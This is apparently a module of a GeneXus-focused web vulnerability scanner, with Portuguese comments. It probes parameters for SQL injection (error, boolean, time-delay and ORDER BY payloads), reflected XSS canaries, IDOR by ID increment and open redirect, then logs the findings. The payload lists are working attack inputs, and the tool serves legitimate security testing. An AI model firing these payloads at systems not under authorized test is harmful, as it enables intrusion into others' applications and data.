"""
GXHunter :: modules.injection
SQL Injection, XSS refletido, IDOR e open redirect em parametros GeneXus.

Nota importante sobre onde procurar SQLi em GeneXus: o codigo que o GeneXus
gera a partir de For Each e de Data Selector e PARAMETRIZADO. Logo, SQLi em
aplicacao GeneXus quase nunca esta no filtro comum. Ela esta em:
  (a) campo de ORDENACAO de grid, porque ORDER BY nao aceita bind de parametro
      e por isso e concatenado;
  (b) Procedure com SQL explicito (comando 'SQL command', Execute statement,
      Data Selector com SQL embutido), que e o que a regra #103 do Security
      Scanner aponta no codigo;
  (c) filtro dinamico montado por concatenacao em codigo customizado.
Por isso o modulo prioriza parametros de ordenacao e de filtro, nessa ordem.

Todo este modulo exige --active: ele envia payload de ataque.
"""

from __future__ import annotations

import html
import random
import re
import statistics
import string
import time
import urllib.parse
from typing import Any, Dict, List, Optional, Tuple

from ..core.context import ScanContext
from ..core.http import Resp

NAME = "injection"
TITLE = "Injecao (SQLi, XSS), IDOR e open redirect"
PHASE = 10
ACTIVE_ONLY = True

# ---------------------------------------------------------------- SQL payloads
SQL_ERROR_PAYLOADS = ["'", "\"", "')", "' ", "\\", "';"]

SQL_BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("' AND 1=1--", "' AND 1=2--"),
    ("1 AND 1=1", "1 AND 1=2"),
    (") AND 1=1--", ") AND 1=2--"),
]

SQL_TIME_PAYLOADS = [
    ("' AND SLEEP({t})--", "MySQL/MariaDB"),
    ("'; WAITFOR DELAY '0:0:{t}'--", "SQL Server"),
    ("' AND pg_sleep({t})--", "PostgreSQL"),
    ("' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',{t})--", "Oracle"),
]

ORDERBY_PAYLOADS = [
    (",(SELECT 1)--", "subconsulta valida em ORDER BY"),
    (",(SELECT 1 FROM (SELECT SLEEP({t}))x)--", "subconsulta com atraso"),
    ("' --", "quebra de literal no campo de ordenacao"),
    ("1,1", "ordenacao por indice duplicado"),
]

RX_DB_ERROR = re.compile(
    r"Unclosed quotation mark|Incorrect syntax near|SQLServerException|"
    r"ORA-\d{5}|PLS-\d{5}|"
    r"You have an error in your SQL syntax|MySQLSyntaxErrorException|"
    r"PostgreSQL.{0,30}(?:ERROR|syntax error)|"
    r"SQLSTATE\[\w+\]|SQLiteException|"
    r"java\.sql\.SQLException|System\.Data\.SqlClient|"
    r"Microsoft OLE DB Provider|ODBC (?:SQL Server )?Driver|"
    r"DB2 SQL error|Sybase message|"
    r"quoted string not properly terminated|"
    r"column .{1,40} does not exist|"
    r"Conversion failed when converting", re.I)

# ---------------------------------------------------------------- XSS payloads
XSS_CONTEXTS = [
    ("<gxh{id}>", "tag HTML bruta refletida (contexto de elemento)"),
    ("\"'><gxh{id}>", "quebra de atributo seguida de tag"),
    ("';gxh{id}//", "contexto de string JavaScript"),
    ("javascript:gxh{id}", "contexto de URL/href"),
]

REDIRECT_TARGET = "https://gxhunter-open-redirect.example/probe"


def run(ctx: ScanContext) -> None:
    c = ctx.console
    if not ctx.is_active:
        c.detail("Modulo de injecao exige --active (envia payload de ataque)")
        ctx.note("injection", "modulo nao executado: requer --active")
        return

    points = _collect_points(ctx)
    if not points:
        c.warn("Nenhum ponto de injecao identificado "
               "(sem formulario nem parametro descoberto)")
        return

    cap = int(getattr(ctx.opts, "max_injection_points", 40) or 40)
    points = points[:cap]
    ctx.wordlist_stats["injection_points"] = len(points)
    c.step(f"Testando injecao em {len(points)} pontos "
           f"(prioridade: ordenacao > filtro > identificador)")
    for p in points[:8]:
        c.detail(f"ponto: {p['param']} ({p['kind']}) em {p['url']}")

    for p in points:
        try:
            _test_point(ctx, p)
        except Exception as e:
            ctx.console.detail(f"erro no ponto {p['param']}: {type(e).__name__}: {e}")

    _test_idor(ctx, points)
    _test_open_redirect(ctx, points)
    ctx.event(NAME, f"{len(points)} pontos de injecao testados")


# --------------------------------------------------------------------------- #

PRIORITY = {"sort": 0, "filter": 1, "attribute": 2, "identifier": 3,
            "formfield": 4, "variable": 5, "paging": 6, "other": 7,
            "redirect": 7, "file": 7}


def _collect_points(ctx: ScanContext) -> List[Dict[str, Any]]:
    """Monta a lista de pontos de injecao, ordenada por probabilidade."""
    pts: List[Dict[str, Any]] = []
    seen: set = set()

    def push(url: str, param: str, kind: str, value: str, method: str = "GET",
             form: Optional[Dict] = None) -> None:
        key = (url, param, method)
        if key in seen or param.lower() in ("gxstate", "__viewstate",
                                            "__eventvalidation", "gxcmpcontext"):
            return
        seen.add(key)
        pts.append({"url": url, "param": param, "kind": kind,
                    "value": value or "1", "method": method, "form": form})

    # 1. parametros descobertos em objetos confirmados
    #
    # A URL de teste tem de ser a do objeto ONDE o parametro foi visto. Usar
    # "o primeiro objeto confirmado" como atalho faz o teste cair num objeto
    # protegido, que responde 302 para o login, e todo o resultado e descartado.
    # Objeto aberto vem primeiro na lista de fallback pelo mesmo motivo.
    def _rank(o):
        return (0 if (o.get("anon_access") or o.get("access")) == "open" else 1,
                o["name"])

    confirmed_objs = sorted(
        [o for o in ctx.objects.values() if o.get("confirmed") and o.get("urls")],
        key=_rank)
    obj_urls = [o["urls"][0] for o in confirmed_objs]
    by_name = {o["name"].upper(): o["urls"][0] for o in confirmed_objs}

    for name, p in ctx.params.items():
        kind = p.get("kind", "other")
        if kind in ("gxstate", "gxcontext", "viewstate"):
            continue
        val = str(p.get("value_sample") or "").strip() or "1"
        for where in p.get("seen_in", [])[:2]:
            url = None
            # "WRELATORIOADM (querystring)" ou "WUSERS (/WUSERS.aspx)"
            m = re.search(r"\((/[^)]*)\)", where)
            if m:
                url = m.group(1)
            else:
                owner = where.split("(")[0].strip().upper()
                url = by_name.get(owner)
            if not url:
                url = obj_urls[0] if obj_urls else "/"
            push(url, name, kind, val)

    # 2. campos de formulario (POST)
    for f in ctx.forms[:12]:
        action = f.get("action") or f.get("page") or "/"
        if not action.startswith("/") and not action.startswith("http"):
            action = "/" + action
        for fld in f.get("fields", []):
            nm, typ = fld["name"], (fld.get("type") or "").lower()
            if typ in ("submit", "button", "image", "reset", "file"):
                continue
            from ..core.context import classify_param
            push(action, nm, classify_param(nm), fld.get("value", ""),
                 method=f.get("method", "POST"), form=f)

    # 3. se nada veio, testa parametros de grid canonicos nos objetos abertos
    if not pts and obj_urls:
        for url in obj_urls[:6]:
            for nm, kind in (("GXM_gxp0_SortField", "sort"), ("SortedBy", "sort"),
                             ("Filtro", "filter"), ("Id", "identifier")):
                push(url, nm, kind, "1")

    pts.sort(key=lambda p: (PRIORITY.get(p["kind"], 9), p["param"]))
    return pts


def _send(ctx: ScanContext, p: Dict[str, Any], value: str, tag: str) -> Resp:
    """Envia o valor no parametro, respeitando GET/POST e demais campos do form."""
    if p["method"].upper() == "POST":
        data: Dict[str, str] = {}
        form = p.get("form")
        if form:
            for fld in form.get("fields", []):
                data[fld["name"]] = fld.get("value", "")
        data[p["param"]] = value
        data.setdefault("_EventName", "ENTER")
        return ctx.http.post(p["url"], data=data, tag=tag)
    sep = "&" if "?" in p["url"] else "?"
    return ctx.http.get(f"{p['url']}{sep}{p['param']}={urllib.parse.quote(value)}",
                        tag=tag)


def _similar(a: Resp, b: Resp) -> float:
    import difflib
    def norm(s: str) -> str:
        s = re.sub(r"\b[0-9a-fA-F]{16,}\b", "", s[:20000])
        s = re.sub(r"\d", "0", s)
        return re.sub(r"\s+", " ", s)
    return difflib.SequenceMatcher(None, norm(a.body), norm(b.body)).ratio()


def _test_point(ctx: ScanContext, p: Dict[str, Any]) -> None:
    c = ctx.console
    base = _send(ctx, p, p["value"] or "1", "inj:baseline")
    if not base.ok:
        return

    # ---------------------------------------------------------- erro de SQL
    for payload in SQL_ERROR_PAYLOADS:
        r = _send(ctx, p, (p["value"] or "1") + payload, "inj:sqli-error")
        if not r.ok:
            continue
        m = RX_DB_ERROR.search(r.body[:60000])
        if m and not RX_DB_ERROR.search(base.body[:60000]):
            snippet = r.body[max(0, m.start() - 150):m.end() + 300]
            c.finding("critical", f"SQLi por erro de banco em {p['param']}", p["url"])
            ctx.findings.add(
                "gx-sqli", module=NAME, target=ctx.http.url(p["url"]),
                param=p["param"], confidence="confirmed",
                summary=(f"O parametro {p['param']} ({p['kind']}) em {p['method']} "
                         f"{p['url']} retornou erro de sintaxe SQL do banco ao receber "
                         f"o payload {payload!r}, enquanto a requisicao de referencia "
                         f"nao produziu erro. Mensagem: "
                         f"{m.group(0)[:120]}"),
                detail={"payload": payload, "parametro": p["param"],
                        "tipo_de_parametro": p["kind"], "metodo": p["method"],
                        "erro": m.group(0)[:200]},
                evidence=[base.to_evidence(500),
                          {"tipo": "resposta com payload", "valor": snippet[:1400],
                           "url": r.url, "status": r.status}])
            return  # ponto confirmado, nao precisa dos outros vetores

    # --------------------------------------------------------- boolean-based
    for true_p, false_p in SQL_BOOLEAN_PAIRS:
        rt = _send(ctx, p, (p["value"] or "1") + true_p, "inj:sqli-true")
        rf = _send(ctx, p, (p["value"] or "1") + false_p, "inj:sqli-false")
        if not (rt.ok and rf.ok) or rt.status >= 500 or rf.status >= 500:
            continue
        sim_tf = _similar(rt, rf)
        sim_bt = _similar(base, rt)
        # verdadeiro ~ baseline, falso diferente dos dois
        if sim_tf < 0.90 and sim_bt > 0.95:
            # repete para descartar conteudo dinamico
            rt2 = _send(ctx, p, (p["value"] or "1") + true_p, "inj:sqli-true2")
            rf2 = _send(ctx, p, (p["value"] or "1") + false_p, "inj:sqli-false2")
            if not (rt2.ok and rf2.ok):
                continue
            if _similar(rt, rt2) > 0.97 and _similar(rf, rf2) > 0.97 and \
                    _similar(rt2, rf2) < 0.90:
                c.finding("critical", f"SQLi boolean-based em {p['param']}", p["url"])
                ctx.findings.add(
                    "gx-sqli", module=NAME, target=ctx.http.url(p["url"]),
                    param=p["param"], confidence="confirmed",
                    summary=(f"O parametro {p['param']} e injetavel por condicao "
                             f"booleana. Com {true_p!r} a resposta e equivalente a "
                             f"referencia (similaridade {sim_bt:.2f}); com {false_p!r} "
                             f"a resposta difere (similaridade {sim_tf:.2f} entre "
                             f"verdadeiro e falso). O par foi repetido e o resultado se "
                             f"manteve estavel (>0.97 de similaridade entre repeticoes), "
                             f"descartando conteudo dinamico."),
                    detail={"payload_verdadeiro": true_p, "payload_falso": false_p,
                            "similaridade_base_verdadeiro": round(sim_bt, 3),
                            "similaridade_verdadeiro_falso": round(sim_tf, 3),
                            "parametro": p["param"], "tipo_de_parametro": p["kind"]},
                    evidence=[rt.to_evidence(700), rf.to_evidence(700)])
                return

    # ------------------------------------------------------------ time-based
    if _test_time_based(ctx, p, base):
        return

    # ---------------------------------------------- ORDER BY (campo de sort)
    if p["kind"] == "sort":
        _test_orderby(ctx, p, base)

    # -------------------------------------------------------------- XSS
    _test_xss(ctx, p, base)


def _test_time_based(ctx: ScanContext, p: Dict[str, Any], base: Resp) -> bool:
    """SQLi por atraso. Exige baseline estavel e confirmacao em dois tempos."""
    c = ctx.console
    delay = int(getattr(ctx.opts, "time_delay", 5) or 5)

    # baseline de tempo: 3 amostras
    times = [base.elapsed]
    for _ in range(2):
        r = _send(ctx, p, p["value"] or "1", "inj:time-baseline")
        if r.ok:
            times.append(r.elapsed)
    if len(times) < 3:
        return False
    t_base = statistics.median(times)
    variacao = max(times) - min(times)
    if t_base > delay * 0.5 or variacao > delay * 0.4:
        c.detail(f"{p['param']}: tempo de referencia instavel. "
                 f"Mediana {t_base:.2f}s, variacao {variacao:.2f}s. "
                 f"Teste por atraso ignorado neste ponto.")
        return False

    for tpl, dbms in SQL_TIME_PAYLOADS:
        payload = tpl.format(t=delay)
        r = _send(ctx, p, (p["value"] or "1") + payload, f"inj:time:{dbms}")
        if not r.ok or r.elapsed < t_base + delay * 0.7:
            continue
        # confirmacao: metade do atraso deve render metade do tempo
        half = int(max(2, delay // 2))
        r2 = _send(ctx, p, (p["value"] or "1") + tpl.format(t=half),
                   f"inj:time-confirm:{dbms}")
        if not r2.ok:
            continue
        ok_half = (t_base + half * 0.6) <= r2.elapsed < (t_base + delay * 0.7)
        if not ok_half:
            c.detail(f"{p['param']}: atraso sem proporcao com o pedido. "
                     f"({r.elapsed:.1f}s para {delay}s, {r2.elapsed:.1f}s para {half}s) "
                     f"- descartado")
            continue
        c.finding("critical", f"SQLi time-based ({dbms}) em {p['param']}", p["url"])
        ctx.findings.add(
            "gx-sqli", module=NAME, target=ctx.http.url(p["url"]),
            param=p["param"], confidence="confirmed",
            summary=(f"O parametro {p['param']} e injetavel por atraso de tempo "
                     f"({dbms}). Tempo de referencia: {t_base:.2f}s (mediana de 3 "
                     f"amostras, variacao {variacao:.2f}s). Com atraso de {delay}s: "
                     f"{r.elapsed:.2f}s. Confirmacao com atraso de {half}s: "
                     f"{r2.elapsed:.2f}s. O tempo acompanhou proporcionalmente o "
                     f"parametro do payload, o que descarta lentidao fortuita."),
            detail={"dbms_provavel": dbms, "payload": payload,
                    "tempo_base_s": round(t_base, 2),
                    "tempo_com_atraso_s": round(r.elapsed, 2),
                    "tempo_confirmacao_s": round(r2.elapsed, 2),
                    "atraso_pedido_s": delay, "atraso_confirmacao_s": half},
            evidence=[r.to_evidence(600), r2.to_evidence(600)])
        return True
    return False


def _test_orderby(ctx: ScanContext, p: Dict[str, Any], base: Resp) -> None:
    c = ctx.console
    delay = int(getattr(ctx.opts, "time_delay", 5) or 5)
    val = p["value"] or "1"
    for tpl, desc in ORDERBY_PAYLOADS:
        payload = val + tpl.format(t=delay)
        r = _send(ctx, p, payload, "inj:orderby")
        if not r.ok:
            continue
        m = RX_DB_ERROR.search(r.body[:60000])
        slow = "SLEEP" in tpl.upper() and r.elapsed > base.elapsed + delay * 0.7
        if not (m or slow):
            continue
        why = ("erro de sintaxe SQL" if m else
               f"atraso de {r.elapsed:.2f}s contra {base.elapsed:.2f}s de referencia")
        c.finding("high", f"Injecao em campo de ordenacao: {p['param']}", p["url"])
        ctx.findings.add(
            "gx-sqli-orderby", module=NAME, target=ctx.http.url(p["url"]),
            param=p["param"], confidence="confirmed" if m else "firm",
            summary=(f"O campo de ordenacao {p['param']} aceita injecao: o payload "
                     f"{payload!r} ({desc}) produziu {why}. ORDER BY nao aceita bind "
                     f"de parametro, portanto este ponto escapa a parametrizacao "
                     f"automatica do codigo gerado pelo GeneXus e precisa de allowlist "
                     f"de colunas no servidor."),
            detail={"payload": payload, "descricao": desc,
                    "erro": (m.group(0)[:200] if m else None),
                    "tempo_s": round(r.elapsed, 2)},
            evidence=[base.to_evidence(500), r.to_evidence(1200)])
        return


def _test_xss(ctx: ScanContext, p: Dict[str, Any], base: Resp) -> None:
    c = ctx.console
    for tpl, ctx_desc in XSS_CONTEXTS:
        canary = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
        payload = tpl.format(id=canary)
        r = _send(ctx, p, payload, "inj:xss")
        if not r.ok or r.status >= 500:
            continue
        body = r.body
        if canary not in body.lower():
            continue
        # o canario voltou: o payload foi escapado?
        raw_marker = payload.replace("{id}", canary)
        escaped = html.escape(raw_marker, quote=True)
        reflected_raw = raw_marker.lower() in body.lower()
        reflected_escaped = escaped.lower() in body.lower()

        if reflected_raw and not reflected_escaped:
            idx = body.lower().find(raw_marker.lower())
            snippet = body[max(0, idx - 200):idx + len(raw_marker) + 200]
            c.finding("high", f"XSS refletido em {p['param']}", p["url"])
            ctx.findings.add(
                "gx-xss-reflected", module=NAME, target=ctx.http.url(p["url"]),
                param=p["param"], confidence="confirmed",
                summary=(f"O parametro {p['param']} reflete o payload "
                         f"{raw_marker!r} SEM escape de HTML na resposta "
                         f"({ctx_desc}). O canario {canary} aparece em contexto "
                         f"executavel. Em GeneXus a causa usual e a propriedade "
                         f"Format do campo definida como HTML/Raw HTML, ou uso de "
                         f"Form.HeaderRawHTML / WriteRawText."),
                detail={"payload": raw_marker, "canario": canary,
                        "contexto": ctx_desc, "parametro": p["param"]},
                evidence=[{"tipo": "reflexao sem escape", "valor": snippet[:1200],
                           "url": r.url, "status": r.status}])
            return
        elif reflected_escaped:
            ctx.note("xss", f"{p['param']} reflete a entrada, porem escapada "
                            f"(comportamento correto)")
            return


def _test_idor(ctx: ScanContext, points: List[Dict[str, Any]]) -> None:
    """Troca o identificador e compara: outro registro voltou?"""
    c = ctx.console
    ids = [p for p in points if p["kind"] == "identifier"
           and re.fullmatch(r"\d{1,9}", str(p["value"]).strip() or "")]
    if not ids:
        return
    ids = ids[:12]
    c.step(f"Testando IDOR em {len(ids)} parametros identificadores")
    for p in ids:
        orig = int(str(p["value"]).strip())
        base = _send(ctx, p, str(orig), "idor:base")
        if not base.ok or base.status != 200:
            continue
        for delta in (1, -1, 2):
            other = orig + delta
            if other <= 0:
                continue
            r = _send(ctx, p, str(other), "idor:probe")
            if not r.ok or r.status != 200:
                continue
            sim = _similar(base, r)
            # mesma estrutura de pagina (sim alto) mas conteudo diferente (nao identico)
            if 0.55 < sim < 0.985 and r.raw_len > 400:
                c.finding("high", f"IDOR provavel em {p['param']}", p["url"])
                ctx.findings.add(
                    "gx-idor", module=NAME, target=ctx.http.url(p["url"]),
                    param=p["param"], confidence="firm",
                    summary=(f"Alterar {p['param']} de {orig} para {other} retornou "
                             f"HTTP 200 com a mesma estrutura de pagina mas conteudo "
                             f"diferente (similaridade {sim:.2f}), indicando que outro "
                             f"registro foi entregue sem verificacao de propriedade. "
                             f"Confirmar com duas contas distintas para descartar que "
                             f"ambos os registros pertencem ao mesmo titular."),
                    detail={"parametro": p["param"], "valor_original": orig,
                            "valor_testado": other, "similaridade": round(sim, 3),
                            "bytes_original": base.raw_len, "bytes_testado": r.raw_len},
                    evidence=[base.to_evidence(800), r.to_evidence(800)])
                break


def _test_open_redirect(ctx: ScanContext, points: List[Dict[str, Any]]) -> None:
    c = ctx.console
    reds = [p for p in points if p["kind"] == "redirect"]
    if not reds:
        return
    c.step(f"Testando open redirect em {len(reds)} parametros")
    for p in reds[:10]:
        for payload in (REDIRECT_TARGET, "//gxhunter-open-redirect.example/probe"):
            r = _send(ctx, p, payload, "openredirect")
            if not r.ok:
                continue
            loc = r.location or ""
            meta = re.search(r'http-equiv=["\']refresh["\'][^>]*url=([^"\'>\s]+)',
                             r.body[:4000], re.I)
            dest = loc or (meta.group(1) if meta else "")
            if "gxhunter-open-redirect.example" in dest:
                c.finding("medium", f"Open redirect em {p['param']}", p["url"])
                ctx.findings.add(
                    "gx-open-redirect", module=NAME, target=ctx.http.url(p["url"]),
                    param=p["param"], confidence="confirmed",
                    summary=(f"O parametro {p['param']} controla o destino do "
                             f"redirecionamento: com o valor {payload!r} a aplicacao "
                             f"respondeu HTTP {r.status} apontando para {dest}."),
                    detail={"payload": payload, "destino": dest, "status": r.status},
                    evidence=[r.to_evidence(600)])
                return
